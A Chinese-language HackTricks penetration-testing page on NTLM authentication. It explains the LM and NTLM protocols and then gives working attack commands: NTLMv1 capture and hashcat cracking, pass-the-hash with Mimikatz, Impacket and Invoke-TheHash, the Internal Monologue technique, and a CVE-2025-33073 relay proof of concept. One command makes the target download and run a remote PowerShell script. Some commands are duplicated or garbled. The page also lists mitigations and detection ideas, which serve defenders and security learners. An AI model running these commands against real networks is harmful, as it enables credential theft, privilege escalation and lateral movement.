# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本信息

在使用 **Windows XP 和 Server 2003** 的环境中，会使用 LM（Lan Manager）哈希，尽管众所周知这些哈希很容易遭到破解。特定的 LM 哈希 `AAD3B435B51404EEAAD3B435B51404EE` 表示未使用 LM，也就是空字符串的哈希值。

默认情况下，**Kerberos** 身份验证协议是主要使用的方式。在特定情况下会使用 NTLM（NT LAN Manager）：没有 Active Directory、域不存在、Kerberos 因配置不当而无法正常工作，或尝试使用 IP 地址而非有效主机名建立连接时。

网络数据包中出现 **“NTLMSSP”** 标头，表示正在进行 NTLM 身份验证。

LM、NTLMv1 和 NTLMv2 身份验证协议由位于 `%windir%\Windows\System32\msv1\_0.dll` 的特定 DLL 提供支持。

**要点**：

- LM 哈希容易受到攻击，空 LM 哈希 (`AAD3B435B51404EEAAD3B435B51404EE`) 表示未使用 LM。
- Kerberos 是默认的身份验证方式，只有在特定条件下才会使用 NTLM。
- 可以通过 “NTLMSSP” 标头识别 NTLM 身份验证数据包。
- 系统文件 `msv1\_0.dll` 支持 LM、NTLMv1 和 NTLMv2 协议。

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM、NTLMv1 和 NTLMv2

你可以检查并配置要使用的协议：

### <span class="translation-source-anchor" id="gui"></span>图形界面

运行 _secpol.msc_ -> 本地策略 -> 安全选项 -> 网络安全：LAN Manager 身份验证级别。共有 6 个级别（从 0 到 5）。

![LM、NTLMv1 和 NTLMv2 - 图形界面：运行 secpol.msc - 本地策略 - 安全选项 - 网络安全：LAN Manager 身份验证级别。共有 6 个级别（从 0 到 5）](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>注册表

这会将级别设置为 5：

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

可能的值：

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>基本 NTLM 域身份验证方案

1. **用户**输入其**凭据**
2. 客户端计算机**发送身份验证请求**，并发送**域名**和**用户名**
3. **服务器**发送**质询**
4. **客户端加密**该**质询**，使用密码的哈希值作为密钥，并将其作为响应发送
5. **服务器向** **域控制器**发送**域名、用户名、质询和响应**。如果**没有**配置 Active Directory，或者域名就是服务器名称，则会**在本地验证**凭据。
6. **域控制器会检查所有信息是否正确**，并将信息发送给服务器

**服务器**和**域控制器**可以通过 **Netlogon** 服务器建立**安全通道**，因为域控制器知道服务器的密码（该密码存储在 **NTDS.DIT** 数据库中）。

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>本地 NTLM 身份验证方案

身份验证过程与**前面提到的相同，但** **服务器**可以在 **SAM** 文件中找到尝试进行身份验证的用户的**哈希值**。因此，**服务器会自行检查**用户是否可以通过身份验证，而不是向域控制器询问。

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>NTLMv1 质询

**质询长度为 8 字节**，**响应长度为 24 字节**。

**NT 哈希（16 字节）** 被分成**3 个各 7 字节的部分**（7B + 7B +（2B+0x00\*5））：**最后一部分以零填充**。然后，使用每个部分分别对**质询**进行**加密**，并将**生成的**加密字节**拼接**起来。总计：8B + 8B + 8B = 24 字节。

**问题**：

- 缺乏**随机性**
- 这 3 个部分可以**分别遭到攻击**，以找出 NT 哈希
- **DES 可以被破解**
- 第 3 个密钥始终由**5 个零**组成。
- 给定**相同的质询**，**响应**也会**相同**。因此，你可以向受害者发送字符串 "**1122334455667788**" 作为**质询**，并使用**预计算的彩虹表**攻击响应。

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1 攻击

在现代环境中，无约束委派已不太常见，但仍可能滥用可访问的**Print Spooler 服务**，诱使其向此类主机进行身份验证。

你可以滥用自己在 AD 上已有的一些凭据/会话，**要求打印机向**某个**由你控制的主机**进行身份验证。然后，使用 `metasploit auxiliary/server/capture/smb` 或 `responder`，你可以将**身份验证质询设置为 1122334455667788**，捕获身份验证尝试；如果使用的是 **NTLMv1**，你就能**破解它**。\
如果你使用的是 `responder`，可以尝试**使用标志 `--lm`**，尝试**降级** **身份验证**。\
_请注意，使用此技术时，必须通过 NTLMv1 执行身份验证（NTLMv2 不适用）。_

请记住，打印机将在身份验证期间使用计算机帐户，而计算机帐户使用的是**很长且随机的密码**，你**可能无法通过常见的** **字典**破解它们。但是，**NTLMv1** 身份验证**使用 DES**（[此处有更多信息](#ntlmv1-challenge)）， 因此，使用一些专门用于破解 DES 的服务就能破解它（例如，可以使用 [https://crack.sh/](https://crack.sh) 或 [https://ntlmv1.com/](https://ntlmv1.com)）。

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>使用 hashcat 攻击 NTLMv1

也可以使用 [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi) 攻击 NTLMv1，该工具会将捕获的 NTLMv1 消息转换为适用于 Hashcat 的格式。<sup>[[1]](#references)</sup>

命令

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

会输出以下内容：

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

创建一个文件，内容如下：

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

运行 hashcat（最好通过 hashtopolis 之类的工具分布式运行），否则需要耗费数天时间。

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

在本例中，我们知道此密码是 password，因此为了演示，我们就作弊一下：

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

现在需要使用 hashcat-utilities 将破解出的 DES 密钥转换为 NTLM 哈希的组成部分：

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

最后一部分：

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

将它们组合起来：

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>NTLMv2 挑战

**挑战长度为 8 字节**，并且会发送**两个响应**：一个长度为**24 字节**，**另一个**的长度则**不定**。

**第一个响应**是使用 **HMAC_MD5** 对由**客户端和域**组成的**字符串**进行加密生成的，并且 使用 **NT 哈希**的 **MD4 哈希**作为**密钥**。然后，使用**结果**作为**密钥**，通过 **HMAC_MD5** 对**挑战**进行加密。此外，**还会添加一个 8 字节的客户端挑战**。总计：24 B。

**第二个响应**由**多个值**生成（新的客户端挑战、用于防止**重放攻击**的**时间戳**……）。

如果你有一个**包含成功身份验证交互的 PCAP 文件**，请提取域、用户名、服务器挑战和 NTLMv2 响应，将捕获内容转换为 Hashcat 格式，然后使用模式 `5600`尝试恢复密码。归档的实操指南仍保留了数据包字段提取步骤，而 Hashcat 的示例则定义了当前接受的格式。<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>哈希传递

**获得受害者的哈希后**，即可用它来**冒充**受害者。\
你需要使用一个**工具**来**执行**使用该**哈希**的**NTLM 身份验证**，**或者**创建一个新的**sessionlogon**，并将该**哈希** **注入**到**LSASS**中， 这样，每当执行**NTLM 身份验证**时，都会使用该**哈希。** 最后一种方式就是 mimikatz 的做法。

**请记住，你也可以使用计算机账户执行哈希传递攻击。**

### **Mimikatz**

**需要以管理员身份运行**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

这会以当前本地用户身份启动进程，同时 LSASS 会将提供的凭据关联到其出站网络登录。之后，你便可以像使用 `runas /netonly` 一样，以提供的用户身份访问网络资源，而无需知道明文密码。

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>从 Linux 执行哈希传递

你可以从 Linux 使用哈希传递，在 Windows 计算机上执行代码。\
[**查看使用 Impacket PsExec 执行哈希传递的实用示例。**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Impacket Windows 编译工具

你可以[在此处下载适用于 Windows 的 Impacket 二进制文件](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries)。

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe**（此时需要指定命令；cmd.exe 和 powershell.exe 不能用于获取交互式 shell）`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- 还有更多 Impacket 二进制文件……

### Invoke-TheHash

你可以从这里获取 PowerShell 脚本：[https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

此函数结合了前述模式。你可以传入**多个主机**、排除指定目标，并选择 _SMBExec、WMIExec、SMBClient，_ 或 _SMBEnum_。如果选择 **SMBExec** 或 **WMIExec**，但未提供 _**Command**_ 参数，它只会检查你是否拥有足够的权限。

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM 哈希传递](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows 凭据编辑器 (WCE)

**需要以管理员身份运行**

此工具执行的操作与 mimikatz 相同（修改 LSASS 内存）。

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>使用用户名和密码手动远程执行 Windows 命令


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>从 Windows 主机提取凭据

更多信息请参阅 [**窃取 Windows 凭据**](../stealing-credentials/README.md)。

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>内部独白攻击

内部独白攻击是一种隐蔽的凭据提取技术，攻击者无需**直接与 LSASS 进程交互**，即可从受害者的计算机中获取 NTLM 哈希。与直接从内存读取哈希、且常被终端安全解决方案或凭据保护程序拦截的 Mimikatz 不同，此攻击利用**通过安全支持提供程序接口 (SSPI) 对 NTLM 身份验证包 (MSV1_0) 进行本地调用**。攻击者首先**降低 NTLM 设置**（例如 LMCompatibilityLevel、NTLMMinClientSec、RestrictSendingNTLMTraffic），以确保允许使用 NetNTLMv1。随后，他们冒充从运行中进程获取的现有用户令牌，并在本地触发 NTLM 身份验证，使用已知质询生成 NetNTLMv1 响应。<sup>[[4]](#references)</sup>

捕获这些 NetNTLMv1 响应后，攻击者可以使用**预先计算的彩虹表**快速还原原始 NTLM 哈希，从而进一步发动哈希传递攻击，实现横向移动。关键在于，内部独白攻击不会产生网络流量、注入代码或触发直接内存转储，因此能保持隐蔽，相较于 Mimikatz 等传统方法，防御者更难检测到它。

如果因强制实施的安全策略而不接受 NetNTLMv1，攻击者可能无法获取 NetNTLMv1 响应。

为应对这种情况，内部独白工具已更新：它会使用 `AcceptSecurityContext()` 动态获取服务器令牌，以便在 NetNTLMv1 失败时仍能**捕获 NetNTLMv2 响应**。虽然 NetNTLMv2 更难破解，但在有限情况下，它仍可能被用于中继攻击或离线暴力破解。

PoC 可在 **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)** 中找到。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM 中继与 Responder

**点击此处阅读有关如何实施这些攻击的详细指南：**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>从网络捕获数据中解析 NTLM 质询

**你可以使用** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>通过序列化 SPN 进行 NTLM 和 Kerberos *反射*攻击 (CVE-2025-33073)

Windows 包含多种缓解措施，旨在阻止*反射*攻击：这类攻击会将源自主机的 NTLM（或 Kerberos）身份验证中继回**同一台**主机，以获取 SYSTEM 权限。  

Microsoft 通过 MS08-068 (SMB→SMB)、MS09-013 (HTTP→SMB)、MS15-076 (DCOM→DCOM) 及后续补丁破坏了大多数公开攻击链， 然而，**CVE-2025-33073** 表明，仍可利用 **SMB 客户端截断包含** *封送*（序列化）目标信息的服务主体名称 (SPN) 这一行为绕过这些保护。<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>漏洞简述
1. 攻击者注册一个 **DNS A 记录**，其标签编码了一个封送后的 SPN，例如：
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. 诱使受害者向该主机名进行身份验证（PetitPotam、DFSCoerce 等）。
3. 当 SMB 客户端将目标字符串 `cifs/srv11UWhRCAAAAA…` 传递给 `lsasrv!LsapCheckMarshalledTargetInfo` 时，对 `CredUnmarshalTargetInfo` 的调用会**剥除**序列化数据块，留下 **`cifs/srv1`**。
4. 此时，`msv1_0!SspIsTargetLocalhost`（或对应的 Kerberos 函数）会将目标视为*本地主机*，因为较短的主机部分与计算机名 (`SRV1`) 相符。
5. 因此，服务器会设置 `NTLMSSP_NEGOTIATE_LOCAL_CALL`，并将 **LSASS 的 SYSTEM 访问令牌**注入上下文中（对于 Kerberos，则会创建标记为 SYSTEM 的子会话密钥）。
6. 使用 `ntlmrelayx.py` **或** `krbrelayx.py` 中继该身份验证，即可在同一主机上获得完整的 SYSTEM 权限。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>快速 PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>补丁与缓解措施
* 针对 **CVE-2025-33073** 的 KB 补丁在 `mrxsmb.sys::SmbCeCreateSrvCall` 中增加了检查，可阻止目标包含封送信息（`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`）的任何 SMB 连接。<sup>[[5]](#references)[[6]](#references)</sup>
* 在 SMB 中继目标上强制启用 **SMB 签名**。对于其他目标，应评估该协议自身的签名或扩展保护要求以及补丁级别；仅凭 SMB 签名无法判断是否可能进行 HTTPS WinRM 中继。
* 监控类似 `*<base64>...*` 的 DNS 记录，并阻止强制认证途径（PetitPotam、DFSCoerce、AuthIP 等）。

### <span class="translation-source-anchor" id="detection-ideas"></span>检测思路
* 网络捕获中出现 `NTLMSSP_NEGOTIATE_LOCAL_CALL`，且客户端 IP ≠ 服务器 IP。
* Kerberos AP-REQ 包含子会话密钥，且客户端主体与主机名相同。
* Windows 事件 4624/4648 中的 SYSTEM 登录后，紧接着出现来自同一主机的远程 SMB 写入。<sup>[[5]](#references)</sup>

序列化的目标信息 DNS 名称也可将受诱导的身份验证导向攻击者，从而通过**跨协议中继**攻击 AD CS Web 注册端点。这与同主机反射是不同的结果：必须单独评估 [ESC8 注册条件](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)、DNS 写入权限、强制认证途径以及目标的补丁级别。

有关利用 **SMB 任意端口**和 **TCP 连接复用**，以到达 `NT AUTHORITY\SYSTEM` 的**2026 年 3 月**本地反射变体，请参阅：

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料
- [1] [evilmog/ntlmv1-multi – NTLMv1 多功能工具](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcat 示例哈希 – NetNTLMv2（模式 5600）](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell 哈希传递工具](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [内存单声道攻击：无需访问 LSASS 即可获取 NTLM 哈希](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM 反射已死，NTLM 反射万岁!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [破解 NTLMv2 哈希 – 801Labs（互联网档案馆）](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
